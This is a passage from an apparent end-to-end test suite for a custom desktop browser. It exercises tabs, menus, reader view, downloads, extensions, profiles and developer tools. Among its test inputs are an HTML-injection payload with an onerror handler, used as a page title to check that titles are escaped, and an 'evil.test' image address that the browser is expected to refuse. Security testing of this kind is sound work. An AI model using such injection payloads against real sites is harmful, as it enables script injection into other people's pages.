    await popupKey("ArrowUp", 38); same(await at(), "Help", "last");
    await popupKey("Home", 36); await popupKey("d", 68); same(await at(), "Downloads", "letter");
    await popupKey("Escape", 27); await popupGone();
  });
  await test("the menus of tabs and pages look the same, and act", async () => {
    await go(base + "/link", "Link");
    const s = await state(), n = s.tabs.length;
    await send("tab_menu", { id: s.active, x: 50, y: 30 });
    await popupOpen("Duplicate"); await pick("Pin");
    await until("pinned", async () => (await state()).tabs.find(t => t.id === s.active).pinned);
    await send("tab_menu", { id: s.active, x: 50, y: 30 }); await popupOpen("Unpin"); await pick("Unpin");
    const right = async () => { for (const type of ["mousePressed", "mouseReleased"]) await cdp(await site("/link"), "Input.dispatchMouseEvent", { type, x: 100, y: 100, button: "right", clickCount: 1 }); };
    await right();
    const text = await popupOpen("Open link in new tab");
    if (!text.includes("Inspect")) throw new Error(text);
    await pick("Open link in new tab"); await popupGone();
    await until("link opened", async () => (await state()).tabs.length === n + 1);
    await send("close_tab", { id: (await state()).tabs.find(t => !s.tabs.some(o => o.id === t.id)).id });
    await focusOn();
    await send("select_tab", { id: s.active });
    await right(); same(/Open link in/.test(await popupOpen("Open link after focusing")), false, "opening in focus mode");
    await popupKey("Escape", 27); await popupGone();
    await click("#menu"); same(/New tab|New window|Search tabs/.test(await popupOpen("Leave focus mode")), false, "opening in the menu");
    await pick("Leave focus mode"); await until("left", async () => !(await state()).focus);
  });
  await test("a question waits, and only a clear yes means yes", async () => {
    await go(base + "/", "Home");
    send("clear_data"); await popupOpen("signed out"); await sleep(500);
    same(await run(await popup(), "document.activeElement.textContent"), "Cancel", "chosen first");
    await popupKey("Escape", 27); await popupGone();
    await menuAt(); await more("History", "History panel"); await run(await popup(), `document.querySelector(".fly button").click()`); await until("history", async () => (await state()).view === "history");
    const rows = () => ui().then(u => run(u, "document.querySelectorAll('#list .row').length"));
    const had = await until("rows", rows);
    clickText("Clear history"); await popupOpen("undone"); await sleep(500); await pick("Cancel"); await popupGone();
    same(await rows(), had, "kept");
    clickText("Clear history"); await popupOpen("undone"); await sleep(500); await pick("Clear history"); await popupGone();
    await until("cleared", async () => await rows() === 0);
    await send("close_view");
  });
  await test("typing offers open tabs, favorites and visited pages", async () => {
    await go(base + "/evil-title", '<img src=x onerror="document.title=\'HACKED\'">');
    await go(base + "/second", "Second");
    await send("shortcut", { name: "new_tab" });
    await until("new tab", async () => (await state()).view === "start");
    const n = (await state()).tabs.length;
    await type("#address", "secon");
    const text = await popupOpen("Second");
    if (!text.includes("Search Google") || !text.includes("Switch to tab")) throw new Error(text);
    await until("fills", async () => run(await ui(), "offered.fills.length > 1"));
    await uiKey("#address", "ArrowDown");
    same(await run(await ui(), "$('address').value"), base + "/second", "filled in");
    await until("marked", async () => run(await popup(), "[...document.querySelectorAll('.row')].findIndex(r => r.classList.contains('marked')) === 1"));
    await uiKey("#address", "Enter"); await popupGone();
    await until("switched", async () => { const s = await state(); return s.tabs.length === n && s.tabs.find(t => t.id === s.active).title === "Second"; });
    await type("#address", "onerror"); await popupOpen("<img");
    same(await run(await popup(), "[!!document.querySelector('img[src=x]'), document.title]"), [false, "Dust menu"], "title as text");
    await uiKey("#address", "Escape"); await popupGone();
    await type("#address", "zzz"); await popupOpen("zzz"); await type("#address", ""); await popupGone();
  });
  await test("private windows offer no visited pages", async () => {
    const old = (await uis()).map(t => t.id);
    await send("shortcut", { name: "private_window" });
    const added = await until("private window", async () => (await uis()).find(t => !old.includes(t.id)));
    await until("ready", async () => run(added, "!!state?.private"));
    front = (await uis()).findIndex(t => t.id === added.id);
    await type("#address", "second");
    const text = await popupOpen("second"); await popupKey("Escape", 27); await popupGone();
    await send("shortcut", { name: "close_window" }); front = 0;
    await until("closed", async () => (await uis()).length === old.length);
    same(text.includes(base), false, "visited page or open tab shown");
  });
  await test("tab search finds a tab and goes to it", async () => {
    await send("shortcut", { name: "search_tabs" });
    await popupOpen("This tab");
    const wanted = (await state()).tabs.find(t => t.id !== undefined && t.title === "New tab");
    await run(await popup(), `(b => { b.value = "new"; b.dispatchEvent(new Event("input")); })(document.querySelector("input"))`);
    same(await run(await popup(), "document.querySelectorAll('.row').length"), (await state()).tabs.filter(t => /new/i.test(t.title)).length, "found");
    await popupKey("Enter", 13); await popupGone();
    await until("there", async () => (await state()).active === wanted.id);
    await send("close_tab", { id: wanted.id });
  });
  await test("the reader view shows an article as plain text", async () => {
    await go(base + "/", "Home"); same((await state()).readable, false, "offered for a short page");
    await go(base + "/article", "Story");
    await until("offered", async () => (await state()).readable);
    await click("#reader"); await until("reader", async () => (await state()).view === "reader");
    const text = await until("text", async () => run(await ui(), "document.getElementById('article').innerText"));
    if (/Menu words|Footer words/.test(text) || !/First part[^]*Fourth part[^]*<b>Later<\/b>[^]*Someone said it[^]*let x = 1/.test(text) || !text.includes("A. Writer")) throw new Error(text);
    same((await state()).address, base + "/article", "address");
    await send("shortcut", { name: "reader" }); await until("left", async () => (await state()).view === "web");
    await send("shortcut", { name: "reader" }); await until("again", async () => (await state()).view === "reader");
    await go(base + "/second", "Second");
  });
  part = 2;
  await test("every shortcut is listed under F1", async () => {
    await send("shortcut", { name: "help" });
    await until("list", async () => run(await ui(), `document.querySelectorAll(".key[data-name]").length > 35`));
    await send("close_view");
  });
  await test("settings are saved", async () => {
    await send("set_theme", { theme: "Dark" });
    await send("set_search", { name: "Bing" });
    await until("settings", async () => { const s = await state(); return s.dark && s.settings.engine === "Bing"; });
    await send("set_search", { name: "Made up" });
    same((await state()).settings.engine, "Bing", "engine");
  });
  let before;
  await test("tabs come back after a restart", async () => {
    before = (await state()).tabs.map(t => t.title);
    same((await state()).tabs[0].pinned, true, "pinned before");
    await stop();
    await launch();
    await until("tabs", async () => (await state()).tabs.length === before.length);
    same((await state()).dark, true, "theme kept");
    same((await state()).tabs[0].pinned, true, "pinned after");
  });
  part = 3;
  if (!wantedPart || wantedPart === part) {
    await stop();
    process.env.BROWSER_TEST_SLEEP_MS = "1500";
    await launch();
  }
  await test("unused tabs sleep, pinned ones do not, and they wake when opened", async () => {
    await go(base + "/busy", "Busy"); const busy = (await state()).active;
    await send("shortcut", { name: "new_tab" }); await go(base + "/box", "Box"); const box = (await state()).active;
    await send("tab_menu", { id: box, x: 20, y: 20 }); await popupOpen("Pin"); await pick("Pin");
    await send("shortcut", { name: "new_tab" });
    const tab = async id => (await state()).tabs.find(t => t.id === id);
    await until("asleep", async () => (await tab(busy)).asleep, 12000);
    await sleep(800); same((await tab(box)).asleep, false, "pinned");
    await send("select_tab", { id: busy }); await until("awake", async () => !(await tab(busy)).asleep);
    const n = await until("running", async () => run(await site("/busy"), "n")); await sleep(300);
    same(await run(await site("/busy"), "n") > n, true, "carries on");
  });
  await test("a page that slept for long is closed if nothing is lost, and comes back to its place", async () => {
    await stop(); process.env.BROWSER_TEST_SLEEP_MS = "700"; process.env.BROWSER_TEST_PUT_AWAY_MS = "1500"; await launch();
    const open = async (address, title) => { await send("go", { text: base + address, new_tab: true }); await until(title, async () => { const s = await state(); return !s.loading && s.tabs.find(t => t.id === s.active).title === title; }); return (await state()).active; };
    const tall = await open("/box?tall", "Tall"), typed = await open("/box?typed", "Typed"), stepped = await open("/second", "Second"); await go(base + "/icon", "Icon");
    await send("select_tab", { id: typed }); await until("typed", async () => run(await site("/box?typed"), `document.getElementById("box").value = "a long letter"; true`));
    await send("select_tab", { id: tall }); await until("scrolled", async () => run(await site("/box?tall"), `document.visibilityState === "visible" && (scrollTo(0, 900), scrollY === 900)`));
    const visits = () => JSON.parse(fs.readFileSync(path.join(dir, "history.json"), "utf8")).filter(p => p.url.endsWith("/box?tall")).length, before = visits();
    await send("shortcut", { name: "new_tab" }); await until("closed", async () => !(await site("/box?tall")), 12000); await sleep(1500);
    same([!!(await site("/box?typed")), !!(await site("/icon"))], [true, true], "pages with something to lose");
    const tab = (await state()).tabs.find(t => t.id === tall); same([tab.title, tab.asleep], ["Tall", true], "its tab");
    await send("select_tab", { id: tall }); await until("back in its place", async () => run(await site("/box?tall"), "scrollY === 900"));
    await until("loaded", async () => { const s = await state(); return s.address === base + "/box?tall" && s.tabs.find(t => t.id === tall).title === "Tall" && !s.loading; }); same(visits(), before, "visits in the history");
    await send("select_tab", { id: stepped }); await until("the way back", async () => (await state()).can_back);
    delete process.env.BROWSER_TEST_PUT_AWAY_MS;
  });
  part = 4;
  const css = async (selector, what) => run(await ui(), `getComputedStyle(document.querySelector(${JSON.stringify(selector)}))[${JSON.stringify(what)}]`);
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const setLook = async change => run(await ui(), `setLook(look => { ${change} })`);
  const panel = async name => { if ((await state()).panel !== name) await send("panel", { name }); await until("panel " + name, async () => (await state()).panel === name); };
  await test("a colour changes the whole browser, menus too, and private windows keep theirs", async () => {
    const before = await css("#strip", "backgroundColor");
    await setLook(`look.style.color = "#c7403c"`);
    const red = await until("other colour", async () => { const c = await css("#strip", "backgroundColor"); return c !== before && c; });
    await click("#menu"); await popupOpen("New tab");
    const [bar, menu] = [await css("#chrome", "backgroundColor"), await run(await popup(), "getComputedStyle(document.body).backgroundColor")];
    same(menu, bar, "menu colour"); await popupKey("Escape", 27); await popupGone();
    const known = (await uis()).map(t => t.id);
    await send("shortcut", { name: "private_window" });
    const other = await until("private window", async () => { const t = (await uis()).find(t => !known.includes(t.id)); return t && await run(t, "!!state") && t; });
    same(await run(other, `getComputedStyle(document.querySelector("#strip")).backgroundColor`), "rgb(23, 19, 42)", "private");
    await run(other, `send("close")`).catch(() => {}); await until("closed", async () => (await uis()).length === known.length);
    await setLook(`look.style.color = null`);
    await until("back", async () => (await css("#strip", "backgroundColor")) === before);
    if (red === before) throw new Error("no change");
  });
  await test("the Customize panel sets every part, and a theme can be saved and used again", async () => {
    await send("set_theme", { theme: "Light" });
    await until("light controls", async () => (await css("html", "colorScheme")) === "light");
    await panel("customize");
    await run(await ui(), `(i => { i.value = "#204060"; i.dispatchEvent(new Event("input", { bubbles: true })); i.dispatchEvent(new Event("change", { bubbles: true })); })(document.querySelector('[data-part="strip"]'))`);
    await until("tab row", async () => (await css("#strip", "backgroundColor")) === "rgb(32, 64, 96)");
    await until("readable names", async () => { const c = (await css("#new-tab", "color")).match(/\d+/g); return Number(c[0]) > 120; });
    await run(await ui(), `$("theme-name").value = "Mine"; $("save-theme").click()`);
    await seen("saved", `state.look.saved.length === 1`);
    await clickText("Back to Dust's own look");
    await until("normal", async () => (await css("#strip", "backgroundColor")) === "rgb(231, 228, 224)");
    await run(await ui(), `document.querySelector('[data-theme="Mine"]').click()`);
    await until("used again", async () => (await css("#strip", "backgroundColor")) === "rgb(32, 64, 96)");
    await stop(); await launch();
    await until("kept", async () => (await css("#strip", "backgroundColor")) === "rgb(32, 64, 96)");
    await setLook(`look.style.light = {}; look.saved = []`);
  });
  await test("a panel opens beside the website, which gets narrower and stays usable", async () => {
    await go(base + "/link", "Link");
    const wide = await run(await site("/link"), "innerWidth");
    await panel("history");
    const narrow = await until("narrower", async () => { const n = await run(await site("/link"), "innerWidth"); return n < wide && n; });
    const width = await run(await ui(), `$("panel").offsetWidth`);
    if (Math.abs(wide - narrow - width) > 2) throw new Error(`${wide} - ${narrow} is not ${width}`);
    await seen("the page in the list", `[...document.querySelectorAll("#panel .row")].some(r => r.textContent.includes("Link"))`);
    await click("#panel-close");
    await until("wide again", async () => (await run(await site("/link"), "innerWidth")) === wide);
  });
  await test("every button of the toolbar does its work, and can be taken away", async () => {
    await go(base, "Home");
    same((await state()).look.buttons, ["extensions", "media", "downloads", "profile"], "at first");
    await send("set_look", { look: { ...(await state()).look, buttons: ["extensions", "private", "history", "copy_link", "devtools", "media", "downloads", "profile"] } });
    for (const name of ["extensions", "private", "history", "copy_link", "devtools", "media", "downloads", "profile"]) await seen(name, `!!document.querySelector('#buttons [data-button="${name}"]')`);
    await click('[data-button="copy_link"]');
    await until("said so", async () => (await state()).notice === "Link copied.");
    await click('[data-button="history"]'); await until("history", async () => (await state()).panel === "history");
    await click('[data-button="history"]'); await until("closed", async () => (await state()).panel === null);
    await click('[data-button="media"]'); await until("media", async () => (await state()).panel === "media");
    const known = (await uis()).length;
    await click('[data-button="private"]'); await until("private window", async () => (await uis()).length === known + 1);
    for (const t of await uis()) if (await until("its state", async () => (await run(t, "state && [state.private]"))).then(s => s[0])) await run(t, `send("close")`).catch(() => {});
    await until("closed", async () => (await uis()).length === known);
    await panel("customize");
    await run(await ui(), `document.querySelector('[data-toggle="devtools"]').click()`);
    await seen("gone", `!document.querySelector('#buttons [data-button="devtools"]')`);
    await run(await ui(), `document.querySelector('[data-toggle="devtools"]').click()`);
    await seen("back", `!!document.querySelector('#buttons [data-button="devtools"]')`);
    await send("panel", { name: null });
  });
  await test("bookmarks have a bar, can be renamed and open in a new tab", async () => {
    await go(base, "Home");
    await send("shortcut", { name: "favorite" });
    await seen("in the bar", `document.querySelector("#bookmark-row button")?.textContent.includes("Home")`);
    await send("rename_favorite", { url: base + "/", title: "<i>Mine</i>" });
    await seen("renamed", `document.querySelector("#bookmark-row button .name").textContent === "<i>Mine</i>"`);
    const n = (await state()).tabs.length;
    await run(await ui(), `document.querySelector("#bookmark-row button").dispatchEvent(new MouseEvent("auxclick", { button: 1, bubbles: true }))`);
    await until("behind", async () => (await state()).tabs.length === n + 1);
    await setLook("look.bookmarks_bar = false"); await seen("hidden", `$("bookmarks").hidden`);
    await setLook("look.bookmarks_bar = true"); await seen("shown", `!$("bookmarks").hidden`);
    await run(await ui(), `document.querySelector("#bookmark-row button").dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true }))`);
    await popupOpen("Open in new tab"); await pick("Remove"); await popupGone();
    await seen("removed", `$("bookmarks").hidden`);
    await send("tab_action", { id: (await state()).active, action: "close_others" });
  });
  await test("the downloads page keeps its list, and finds, removes and clears", async () => {
    const [a, b] = [`seven-${stamp}.txt`, `seven-${stamp}.zip`];
    for (const name of [a, b]) { await send("go", { text: `${base}/file/${name}` }); await until(name, async () => (await state()).downloads.find(d => d.name === name && d.done)); }
    await stop(); await launch();
    await send("show_downloads");
    const cards = async () => run(await ui(), `[...document.querySelectorAll("#files .file")].filter(f => !f.hidden).map(f => f.querySelector(".name").textContent)`);
    await until("both", async () => { const c = await cards(); return c.includes(a) && c.includes(b); });
    await run(await ui(), `(i => { i.value = ".zip"; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("#file-search"))`);
    await until("found", async () => JSON.stringify(await cards()) === JSON.stringify([b]));
    fs.rmSync(path.join(downloads, b));
    await run(await ui(), `(i => { i.value = ""; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("#file-search"))`);
    await send("close_view"); await send("show_downloads");
    await seen("noticed as gone", `[...document.querySelectorAll("#files .file")].find(f => f.textContent.includes(${JSON.stringify(b)})).textContent.includes("Moved or deleted")`);
    const id = (await state()).log.find(d => d.name === a).id;
    await send("download_remove", { id });
    await until("removed", async () => !(await cards()).includes(a));
    same(fs.existsSync(path.join(downloads, a)), true, "the file itself stays");
    await send("downloads_clear"); await until("empty", async () => (await cards()).length === 0);
    await send("close_view");
  });
  await test("a download can be paused and continued", async () => {
    await send("go", { text: base + "/slow-file" });
    const slow = async () => (await state()).downloads.find(d => d.name.startsWith("slow-"));
    await until("started", async () => (await slow())?.active);
    await send("download_pause", { id: (await slow()).id });
    await until("paused", async () => { const d = await slow(); return d.paused && d.active; });
    await send("download_cancel", { id: (await slow()).id });
    await until("canceled", async () => !(await slow()).active);
  });
  part = 5;
  await test("tabs form a group that folds, renames, moves together and comes back", async () => {
    await go(base, "Home");
    for (const [p, t] of [["/second", "Second"], ["/box", "Box"], ["/link", "Link"]]) { await send("go", { text: base + p, new_tab: true }); await until(t, async () => { const s = await state(); return s.tabs.find(x => x.id === s.active).title === t && !s.loading; }); }
    const order = async () => (await state()).tabs.map(t => t.title[0] + (t.group ? "*" : "")).join("");
    const id = async title => (await state()).tabs.find(t => t.title === title).id;
    await send("tab_menu", { id: await id("Second"), x: 50, y: 30 }); await popupOpen("Add to new group"); await pick("Add to new group");
    await popupOpen("Ungroup");
    const [g] = (await state()).groups;
    await run(await popup(), `(i => { i.value = "Work"; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("input")); document.querySelector('[data-color="green"]').click()`);
    await until("named", async () => { const [x] = (await state()).groups; return x.name === "Work" && x.color === "green"; });
    await popupKey("Escape", 27); await popupGone();
    await send("tab_menu", { id: await id("Link"), x: 50, y: 30 }); await popupOpen("Add to Work"); await pick("Add to Work"); await popupGone();
    await until("side by side", async () => (await order()) === "HS*L*B");
    await send("move_tab", { id: await id("Box"), to: 2 }); await until("dropped inside", async () => (await order()) === "HS*B*L*");
    await send("move_tab", { id: await id("Box"), to: 0 }); await until("pulled out", async () => (await order()) === "BHS*L*");
    await send("select_tab", { id: await id("Link") });
    await run(await ui(), `document.querySelector(".chip:not([hidden])").click()`);
    await until("folded, and a tab outside it shows", async () => { const s = await state(); return s.groups[0].folded && !s.tabs.find(t => t.id === s.active).group; });
    await sleep(300); same((await middles()).filter(m => m[2] > 1).length, 3, "tabs and the name that take room");
    await stop(); await launch();
    // Tabs that were not opened yet have no title.
    await until("back", async () => { const s = await state(); return s.tabs.map(t => t.group ? "*" : ".").join("") === "..**" && s.groups[0].folded && s.groups[0].name === "Work"; });
    await send("select_tab", { id: (await state()).tabs[2].id }); await until("unfolds for its tab", async () => !(await state()).groups[0].folded);
    await send("group_menu", { group: (await state()).groups[0].id, x: 50, y: 30 }); await popupOpen("Close group"); await pick("Close group"); await popupGone();
    await until("closed", async () => { const s = await state(); return s.tabs.length === 2 && !s.groups.length; });
    if (!g) throw new Error("no group");
  });
  await test("a dragged tab joins the group it is dropped into", async () => {
    await send("go", { text: base + "/second", new_tab: true }); await send("go", { text: base + "/link", new_tab: true });
    await until("four", async () => { const s = await state(); return s.tabs.length === 4 && s.tabs[3].title === "Link"; });
    const [a, , c, d] = (await state()).tabs;
    await send("tab_menu", { id: c.id, x: 50, y: 30 }); await popupOpen("Add to new group"); await pick("Add to new group"); await popupOpen("Ungroup"); await popupKey("Escape", 27); await popupGone();
    await send("tab_menu", { id: d.id, x: 50, y: 30 }); await popupOpen("Add to"); await pick("Add to Group"); await popupGone();
    await until("grouped", async () => (await state()).tabs.filter(t => t.group).length === 2);
    await still();
    const m = await middles(), y = m[0][1] + 6;
    await mouse("mousePressed", m[0][0], y);
    for (let i = 1; i <= 8; i++) await mouse("mouseMoved", m[0][0] + (m[2][0] + 20 - m[0][0]) * i / 8, y);
    await mouse("mouseReleased", m[2][0] + 20, y);
    await until("joined", async () => (await state()).tabs.find(t => t.id === a.id).group);
    await send("tab_action", { id: a.id, action: "close_others" });
    await until("one", async () => (await state()).tabs.length === 1);
  });
  await test("music in any tab can be controlled from the panel", async () => {
    await go(base + "/player", "Player");
    const page = async () => site("/player");
    await run(await page(), "document.getElementById('a').play()", { userGesture: true });
    await until("sound", async () => (await state()).tabs.some(t => t.playing), 12000);
    await send("shortcut", { name: "new_tab" });
    await panel("media");
    await seen("its name as text", `document.querySelector("#panel .media .name")?.textContent === "A <b>song</b>"`);
    await click('#panel .media [data-act="toggle"]');
    await until("paused", async () => run(await page(), "document.getElementById('a').paused"));
    await seen("shown", `document.querySelector('#panel .media [data-act="toggle"]').ariaLabel === "Play"`);
    await click('#panel .media [data-act="toggle"]');
    await until("playing", async () => !(await run(await page(), "document.getElementById('a').paused")));
    await run(await ui(), `(i => { i.value = 30; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector('#panel .media [data-act="volume"]'))`);
    await until("quieter", async () => Math.abs((await run(await page(), "document.getElementById('a').volume")) - 0.3) < 0.01);
    await send("panel", { name: null });
    await send("tab_action", { id: (await state()).active, action: "close_others" });
  });
  await test("passwords and autofill can be switched off and forgotten", async () => {
    same([(await state()).settings.passwords, (await state()).settings.autofill], [true, false], "at first");
    await send("set_passwords", { on: false }); await until("off", async () => !(await state()).settings.passwords);
    await send("set_passwords", { on: true });
    send("forget_passwords"); await popupOpen("saved passwords"); await sleep(500); await pick("Delete passwords");
    await until("done", async () => (await state()).notice.includes("deleted"));
  });
  await test("an extension is asked about, runs, can be switched off and removed", async () => {
    const own = path.join(dir, "my-extension"); fs.mkdirSync(own);
    fs.writeFileSync(path.join(own, "manifest.json"), JSON.stringify({ manifest_version: 3, name: "Test <i>ext</i>", version: "1.0", content_scripts: [{ matches: ["http://127.0.0.1/*"], js: ["c.js"] }], options_page: "o.html" }));
    fs.writeFileSync(path.join(own, "c.js"), "document.documentElement.dataset.extension = 'here'"); fs.writeFileSync(path.join(own, "o.html"), "<title>Options</title>options");
    const zip = path.join(dir, "ext.zip");
    execFileSync("C:/Windows/System32/tar.exe", ["-a", "-cf", zip, "-C", own, "manifest.json", "c.js", "o.html"]);
    await send("show_view", { name: "extensions" });
    await until("page", async () => (await state()).view === "extensions");
    await stop(); process.env.BROWSER_TEST_PICK = zip; await launch(); await go(base, "Home");
    send("extension_add", { folder: false }); const text = await popupOpen("Test <i>ext</i>");
    if (!text.includes("http://127.0.0.1/*")) throw new Error(text);
    await sleep(500); await pick("Add extension");
    const e = await until("listed", async () => (await state()).extensions[0]);
    const runs = async () => { await go(base + "/second", "Second"); await go(base, "Home"); return run(await site(base + "/"), "document.documentElement.dataset.extension ?? null"); };
    await until("runs", async () => (await runs()) === "here");
    await stop(); await launch(); await go(base, "Home"); await until("still runs after a restart", async () => (await runs()) === "here");
    await send("extension_on", { id: e.id, on: false }); await until("off", async () => (await runs()) === null);
    await send("extension_on", { id: e.id, on: true }); await until("on", async () => (await runs()) === "here");
    await send("extension_sites", { id: e.id, sites: ["other.test"] }); await until("not here any more", async () => (await runs()) === null); same((await state()).extensions[0].sites, ["other.test"], "its sites"); await send("show_view", { name: "extensions" }); await until("the chosen site", async () => run(await ui(), `document.querySelector(".works-on .rule")?.textContent.includes("other.test")`)); await shot("extension-sites"); await send("close_view");
    await send("extension_on", { id: e.id, on: false }); await send("extension_sites", { id: e.id, sites: [] }); await sleep(400); same(await runs(), null, "switched off stays off"); await send("extension_on", { id: e.id, on: true }); await until("everywhere again", async () => (await runs()) === "here");
    await send("pin_button", { name: `ext:${e.id}`, on: true }); await send("pin_button", { name: "extensions", on: true }); await until("one group", async () => run(await ui(), `[...document.querySelectorAll("#buttons .together")].map(b => b.dataset.button.slice(0, 4)).join() === "ext:,exte"`)); await shot("extension-group"); await send("pin_button", { name: `ext:${e.id}`, on: false });
    await send("extension_open", { id: e.id, page: "options" });
    await until("its options", async () => { const s = await state(); return s.tabs.find(t => t.id === s.active).title === "Options"; });
    await run(await site(base + "/").then(t => t), `location.href = "chrome-extension://${e.id}/o.html"; 0`).catch(() => {});
    await send("close_tab", { id: (await state()).active });
    send("extension_remove", { id: e.id }); await popupOpen("Remove"); await sleep(500); await pick("Remove");
    await until("gone", async () => !(await state()).extensions.length && (await runs()) === null);
    same(fs.readdirSync(path.join(dir, "Extensions")), [], "its files");
  });
  await test("a profile has its own things, and is deleted only when closed", async () => {
    await go(base, "Home"); await send("shortcut", { name: "favorite" }); await until("bookmark", async () => (await state()).favorite);
    await send("profile_add", { name: "Work", color: "green", open: false });
    const p = await until("listed", async () => (await state()).profiles.find(p => p.name === "Work"));
    await send("profile_open", { id: p.id });
    await until("its folder", () => fs.existsSync(path.join(dir, "Profiles", p.id, "Engine")), 15000);
    send("profile_delete", { id: p.id }); await popupOpen("Delete"); await sleep(500); await pick("Delete profile");
    await until("refused", async () => (await state()).notice.includes("open"));
    await stop(); await launch("--profile", p.id);
    const s = await state(); same([s.profile.name, s.favorites.length, s.profiles.length], ["Work", 0, 2], "the other profile");
    await stop(); await launch();
    same((await state()).favorites.length, 1, "bookmarks of the first");
    send("profile_delete", { id: p.id }); await popupOpen("Delete"); await sleep(500); await pick("Delete profile");
    await until("deleted", async () => (await state()).profiles.length === 1 && !fs.existsSync(path.join(dir, "Profiles", p.id)));
    await send("shortcut", { name: "favorite" });
  });
  await test("the homepage can show the person's own picture, and hide its parts", async () => {
    await send("shortcut", { name: "home" }); await until("start", async () => (await state()).view === "start");
    const dot = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAIAAACQkWg2AAAAFklEQVR4nGM4YSNCEmIY1TCqYfhqAACQMxgQN89sbgAAAABJRU5ErkJggg==";
    await send("set_background", { picture: dot });
    await seen("shown", `document.querySelector(".backdrop")?.naturalWidth === 16`);
    await send("set_background", { picture: "https://evil.test/x.png" }); await sleep(300);
    await seen("not replaced", `document.querySelector(".backdrop")?.src.startsWith("data:")`);
    await click(".customize"); await until("customize", async () => (await state()).panel === "customize"); await send("panel", { name: null });
    await setLook("look.clock = false"); await seen("no clock", `!document.querySelector(".clock")`);
    await setLook("look.clock = true; look.picture = false"); await seen("no picture", `!document.querySelector(".backdrop") && !!document.querySelector(".clock")`);
  });
  part = 6;
  const toolsPage = async () => (await targets()).find(t => t.url.startsWith("devtools://"));
  const inner = async (part, what) => run(await site(part), what);
  // Sizes alone say nothing about what covers what.
  const pageInFront = async part => {
    const [w, h, scale] = await inner(part, "[innerWidth, innerHeight, devicePixelRatio]");
    const front = execFileSync("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", path.join(import.meta.dirname, "front.ps1"), "-ProcessId", child.pid, "-X", 60, "-Y", 300]).toString().trim();
    const [a, b] = front.split("x").map(Number);
    if (Math.abs(a - w * scale) > 3 || Math.abs(b - h * scale) > 3) throw new Error(`in front is ${front}, not the page of ${[w * scale, h * scale]}`);
  };
  await test("a page stays in front of the browser's own view next to a side panel and tools", async () => {
    for (const tab of [false, true]) {
      await send("go", { text: base + "/second", new_tab: tab }); await until("page", async () => { const s = await state(); return s.tabs.length === (tab ? 2 : 1) && s.view === "web" && !s.loading; });
      await send("panel", { name: "history" }); await until("panel", async () => (await state()).panel); await sleep(300);
      if (tab) await send("select_tab", { id: (await state()).tabs[0].id });
      await sleep(300); await pageInFront("/second"); await send("panel", { name: null });
    }
    await send("close_tab", { id: (await state()).tabs[1].id }); await until("one tab", async () => (await state()).tabs.length === 1);
    await send("shortcut", { name: "dev_tools" }); await until("tools", async () => (await state()).tools, 15000); await sleep(500); await pageInFront("/second");
    await send("tools_close"); await until("closed", async () => !(await state()).tools && !(await toolsPage()));
  });
  await test("developer tools open beside the page on its elements, change size and place, and close", async () => {
    await go(base + "/link", "Link");
    const wide = await inner("/link", "innerWidth"), tall = await inner("/link", "innerHeight");
    await send("set_look", { look: { ...(await state()).look, buttons: [...(await state()).look.buttons, "devtools"] } }); await until("its button", async () => run(await ui(), `!!document.querySelector('[data-button="devtools"]')`));
    await click('[data-button="devtools"]');
    const t = await until("tools in the window", async () => (await state()).tools, 15000);
    same(t.side, "right", "side");
    const scale = await run(await ui(), "devicePixelRatio");
    await until("a narrower page", async () => Math.abs(await inner("/link", "innerWidth") + t.width / scale - wide) < 3);
    const tools = await until("their page", toolsPage, 15000);
    // Exactly as large as the room for them, so its own title bar is cut off and nothing of it is missing.
    const fits = async () => { const [w, h] = await run(tools, "[innerWidth, innerHeight]"), now = (await state()).tools; const want = now.side === "right" ? [now.width / scale - 5, now.height / scale - 32] : [now.width / scale, now.height / scale - 37]; if (Math.abs(w - want[0]) > 2 || Math.abs(h - want[1]) > 2) throw new Error(`${[w, h]} is not ${want}`); return true; };
    await until("fits", fits);
    const names = async () => run(tools, `(() => { const o = []; const w = n => { for (const c of n.children ?? []) { if (c.getAttribute?.("role") === "tab") o.push([c.innerText.trim(), c.ariaSelected]); w(c); if (c.shadowRoot) w(c.shadowRoot); } }; w(document); return o; })()`);
    let seen; const tabs = await until("its tabs", async () => { seen = await names(); if (!seen.some(t => t[0] === "Elements")) throw new Error(JSON.stringify([seen, await run(tools, "[innerWidth, document.readyState, document.body?.innerText.slice(0, 200)]")])); return seen; }, 15000);
    if (!tabs.some(t => t[0] === "Elements" && t[1] === "true") || !["Console", "Sources"].every(n => tabs.some(t => t[0] === n)) || tabs.some(t => t[0] === "Welcome")) throw new Error(JSON.stringify(tabs));
    await send("tools_size", { size: Math.round(420 * scale) }); await until("smaller", async () => Math.abs((await state()).tools.width - 420 * scale) < 3); await until("fits again", fits);
    await click("#tools-bottom"); await until("below", async () => (await state()).tools.side === "bottom" && await inner("/link", "innerWidth") === wide && await inner("/link", "innerHeight") < tall - 100); await until("fits below", fits);
    await click("#tools-right"); await until("beside", async () => (await state()).tools.side === "right");
    await send("panel", { name: "history" }); await until("next to a panel", async () => await run(await ui(), `Math.abs($("tools").getBoundingClientRect().right - $("panel").getBoundingClientRect().left) < 2`)); await send("panel", { name: null });
    await send("new_tab"); await until("only in their tab", async () => !(await state()).tools);
    await send("close_tab", { id: (await state()).active }); await until("back", async () => (await state()).tools);
    await click("#tools-close"); await until("closed", async () => !(await state()).tools && !(await toolsPage()) && await inner("/link", "innerWidth") === wide);
    await send("shortcut", { name: "dev_tools" }); await until("open again", async () => (await state()).tools, 15000);
    await send("shortcut", { name: "dev_tools" }); await until("closed again", async () => !(await state()).tools && !(await toolsPage()));
  });
  await test("developer tools have nothing of Copilot, and show the page as wide as a phone", async () => {
    await go(base + "/link", "Link"); await send("shortcut", { name: "dev_tools" }); await until("open", async () => (await state()).tools, 15000); const tools = await until("their page", toolsPage, 15000);
    await until("drawn", async () => run(tools, "!!document.querySelector('.root-view')")); await sleep(1500);
    const text = await run(tools, `(() => { let o = location.search; const w = n => { for (const c of n.children ?? []) { o += " " + (c.title ?? "") + (c.ariaLabel ?? ""); w(c); if (c.shadowRoot) w(c.shadowRoot); } }; w(document); return o; })()`);
